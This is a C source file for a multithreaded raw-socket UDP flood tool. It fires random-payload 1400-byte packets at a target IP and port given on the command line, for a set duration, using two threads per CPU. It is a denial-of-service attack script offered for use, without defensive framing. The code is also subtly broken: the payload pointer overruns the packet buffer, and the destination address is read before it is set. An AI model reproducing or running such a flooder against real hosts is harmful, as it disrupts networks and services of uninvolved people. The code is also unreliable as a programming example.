#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <pthread.h>
#include <time.h>

#define SIZE 1400

struct argsattack{
    char *ip;
    int port;
    int duracion;
    time_t start;
};

unsigned short checksum(unsigned short *ptr, int nbytes) {
    register long sum = 0;
    while (nbytes > 1) { sum += *ptr++; nbytes -= 2; }
    if (nbytes) sum += *(unsigned char*)ptr;
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    return (unsigned short)(~sum);
}

int countcpu(void){
    int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
    if(cpu <= 0){
        fprintf(stderr, "\n[ UDP RAW ] Error de conteo de cpu\n");
        exit(1);
    }
    return cpu * 2; // Probar la *2
}

void *udpraw(void *arg){
    struct argsattack *args = (struct argsattack*)arg;
    unsigned int seed = time(NULL) ^ pthread_self();
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if(sock < 0){
        perror("[ UDP RAW ]");
        return NULL;
    }
    
    int one = 1;
    setsockopt(sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    char packet[SIZE];
    memset(packet, 0, sizeof(packet));
    
    struct iphdr *iph = (struct iphdr*)packet;
    struct udphdr *udph = (struct udphdr*)(packet + sizeof(struct iphdr));
    char *data = packet + sizeof(struct iphdr) + sizeof(struct udphdr);
    
    char *payload = data + sizeof(struct iphdr) + sizeof(struct udphdr);
    size_t payload_len = SIZE - sizeof(struct iphdr) - sizeof(struct udphdr);
    size_t i = 0;
    
    struct sockaddr_in dest;
    dest.sin_family = AF_INET;
    dest.sin_addr.s_addr = iph->daddr;
    
    while(time(NULL) - args->start < args->duracion){
        while(i + 3 < payload_len){
        unsigned int rnd = rand_r(&seed);
        payload[i]     = rnd & 0xFF;
        payload[i+1]   = (rnd >> 8)  & 0xFF;
        payload[i+2]   = (rnd >> 16) & 0xFF;
        payload[i+3]   = (rnd >> 24) & 0xFF;
        i += 4;
    }

    while(i < payload_len){
        payload[i++] = rand_r(&seed) & 0xFF;
    }
    
    iph->ihl = 5;
    iph->version = 4;
    iph->tot_len = htons(SIZE);
    iph->id = htons(rand_r(&seed));
    iph->ttl = 64;
    iph->protocol = IPPROTO_UDP;
    iph->saddr = inet_addr("0.0.0.0");
    iph->daddr = inet_addr(args->ip);
    iph->check = checksum((unsigned short*)packet, sizeof(struct iphdr));

    udph->source = htons(12345);
    udph->dest = htons(args->port);
    udph->len = htons(SIZE - sizeof(struct iphdr));
        sendto(sock, packet, SIZE, 0, (struct sockaddr*)&dest, sizeof(dest));
    }
    
    return NULL;
}

int main(int argc, char *argv[]){
    if(argc != 4){
        fprintf(stderr, "uso: %s <ip> <port> <time>", argv[0]);
        exit(-1);
    }
    struct argsattack args;
    args.ip = argv[1];
    args.port = atoi(argv[2]);
    args.duracion = atoi(argv[3]);
    time_t inicio = time(NULL);
    args.start = inicio;
    
    int tam = countcpu();
    
    pthread_t *thr = calloc(tam, sizeof(pthread_t));
    if(!thr){
        fprintf(stderr, "\n[ UDP RAW ] Error de asignacion de memoria\n");
        exit(1);
    }
    
    for(int i = 0; i < tam; i++){
        if(pthread_create(&thr[i], NULL, udpraw, &args) != 0){
            fprintf(stderr, "\n[ UDP RAW ] Errorbde creacion de hilos\n");
            free(thr);
            exit(1);
        }
    }
    
    printf("\n[ UDP RAW ] Send ip: %s port: %d time: %d", args.ip, args.port, args.duracion);
    fflush(stdout);
    
    for(int i = 0; i < tam; i++){
        pthread_join(thr[i], NULL);
    }
    
    free(thr);
    return 0;
}